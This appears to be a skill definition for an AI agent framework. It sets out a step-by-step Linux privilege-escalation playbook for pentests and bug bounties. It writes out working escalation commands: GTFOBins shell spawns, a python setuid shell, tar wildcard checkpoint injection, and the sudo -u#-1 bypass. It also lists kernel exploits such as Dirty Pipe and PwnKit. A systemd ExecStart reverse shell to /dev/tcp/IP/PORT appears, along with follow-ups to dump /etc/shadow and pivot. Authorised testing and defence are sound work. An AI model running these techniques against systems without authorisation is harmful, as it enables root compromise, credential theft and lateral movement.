---
name: linux-privesc-deepdive
description: Linux privesc: SUID, sudo, cron, capabilities, LD_PRELOAD
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [linux, privesc, suid, sudo, cron, capabilities, kernel, linpeas]
    related_skills: [infra-pentest, rce-anything, network-pivot]
---

# Linux Privilege Escalation Deepdive

Systematic local privilege escalation on Linux hosts: enumerate every classic vector (SUID, sudo rules, cron, file capabilities, kernel version, writable service paths), match each finding to a known abuse technique, and verify with reproductions and negative controls before reporting.

## When to Use

- You obtained a low-privilege shell on a Linux host and need root or another target user.
- Post-exploitation on a compromised box: proving impact by reaching root.
- Auditing a hardened-looking host where no obvious SUID/cron misconfig appears at first glance.
- Preparing a bounty or pentest finding that requires reproducible root steps.

## Procedure

1. **Broad enumeration.** Pull host/kernel (`uname -a`, `cat /etc/os-release`), user context (`id`, `sudo -n -l`), then run `linpeas` (or `linpeas -a` for deeper checks) and capture full output. In parallel, run `pspy` (`./pspy64 > pspy.log 2>&1 &`) for 2–5 minutes to catch hidden cron/systemd activity invisible to `crontab -l`. Check sudo version (`sudo -V`) for CVE matching. *Check:* pspy log and linpeas output saved to disk; sudo/kernel versions recorded verbatim.

2. **SUID/SGID and capabilities.** `find / -perm -4000 -type f 2>/dev/null` (add `-perm -2000` for SGID) and `getcap -r / 2>/dev/null`. Diff results against the distro's default SUID list; every non-default binary is a candidate. Look each one up on GTFOBins and use the exact documented invocation (e.g. `find . -exec /bin/sh -p \;`, `vim -c '!sh'`, `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` for cap_setuid, `tar --checkpoint=1 --checkpoint-action=exec=/bin/sh` for cap_dac_read_search-style abuse). *Check:* each unusual SUID/capability binary has a GTFOBins entry or an explicit "no known abuse" note in your notes file.

3. **Sudo misconfigurations.** Read `sudo -l` output fully. Test: `env_keep`/`env_reset` leaks (LD_PRELOAD, LD_LIBRARY_PATH injected via a compiled shim loaded by an allowed binary per GTFOBins "sudo - LD_PRELOAD"), NOEXEC bypass via interpreter child processes or shell builtins that spawn processes, and wildcard/path entries like `ALL=(ALL) NOPASSWD: /usr/bin/*`. If sudo is <=1.8.28, test the `sudo -u#-1` (u=, g=) ID-missing bug. Confirm `sudo --version`. *Check:* for each sudo entry, you either executed the escalation or wrote down exactly why the entry is safe.

4. **Cron, timers, and PATH hijack.** Enumerate `/etc/crontab`, `/etc/cron.d/*`, `/var/spool/cron/*`, systemd timers (`systemctl list-timers --all`). For each job: is the script writable (`ls -la`), is PATH relative (hijack by writing a malicious `tar`/`backup` into a PATH dir you control), does it call wildcards (classic `tar cf /tmp/x *` wildcard injection: drop `--checkpoint=1` and `--checkpoint-action=exec=sh payload.sh` files in the job's working dir). Compare against pspy output for jobs not on disk configs. *Check:* pspy runtime observed ≥2 minutes with every cron line mapped to its config source or marked "pspy-only".

5. **Kernel CVE match by version.** From the recorded `uname -r`, pick version-matched exploits: Dirty Cow (<=4.8.3 era), Dirty Pipe (5.8 <= ver < 5.16.11 / < 5.15.25), sudo Baron Samedit (sudo 1.8.2–1.8.31p2, 1.9.0–1.9.5p1), PwnKit/polkit pkexec (CVE-2021-4034, nearly all distros pre-2022 patch). Compile/run only after confirming the version window applies — do not blind-run kernelsploit binaries; a wrong-window exploit can panic the box. *Check:* kernel and sudo versions sit inside the CVE's documented vulnerable range before any exploit runs.

6. **Writable service files and path interception.** Check writable units: `find /etc/systemd /lib/systemd -writable -type f 2>/dev/null`, writable `.service`/`.conf` files, `/etc/ld.so.conf.d/`, and writable directories on root-owned daemons' PATH (`echo $PATH` for su'd contexts, `/usr/local/bin` writability). For writable units: add `ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'` then `systemctl daemon-reload && systemctl restart <unit>`. For PATH dirs: place a same-named shim earlier in search order. *Check:* every writable root-owned file found by `-writable` scans has a note stating exploited / not exploitable and why.

## Pitfalls

- GTFOBins techniques fail silently when the binary was compiled without the needed flags (e.g. `vim -c '!sh'` drops privileges if vim is run without `-p` context); always confirm `id` shows root inside the spawned shell, not just that the command exited 0.
- `sudo -l` lies when run through a shim or with a restricted PATH: run `/usr/bin/sudo -l` and also `sudo -n -l` to detect passwordless listing differences.
- pspy needs several minutes of runtime; a 10-second glance misses hourly/daily jobs. Also check `/etc/anacrontab` and user crontabs under `/var/spool/cron/crontabs/`.
- `getcap -r /` output includes setcap itself and ephemeral container layers; filter against a baseline and re-verify the target binary's caps with `getcap <path>` directly.
- Kernel exploits are destructive when run outside their vulnerable window — always verify `uname -r` and distro patch level (e.g. Ubuntu point-release) against the CVE's affected range, and have the host's recovery path known.

## Verification (MANDATORY)

1. Reproduce from zero in a fresh shell session (new SSH login, not the original shell), quoting raw terminal output of each step — enumeration command, exploitation command, and final `id`/`whoami` proving root. Tool-UI summaries, grep summaries, or prior-session history do not count as proof.
2. Negative control: on a host (or user context) without the misconfiguration, run the same technique and confirm it fails (e.g. sudo rule absent → sudo prompts/denies; cap absent → setuid fails). Quote the failing output.
3. Artifact check: re-run the key enumeration commands after ≥60 seconds and after a full re-login; the finding (SUID bit, sudo entry, cron job, capability) must persist. Transient findings (one-shot processes in pspy) need a second observation window to confirm periodicity.
4. Classify every finding as CONFIRMED (root achieved from a fresh session with quoted output) or REJECTED (technique present but escalation failed). Delete all REJECTED findings from the report draft before writing it.

## Handoff

- Root on the host enables **infra-pentest** follow-ups: dump `/etc/shadow`, hash extraction, and internal-network foothold.
- If the host is containerized, use **container-escape** for breakout techniques from the now-root container context.
- Pivot from the root shell into lateral movement with **network-pivot** (SSH keys in `/root/.ssh`, routing, tunneling).
- Package reproducible root findings into a bounty submission with **bug-bounty-reporting**.
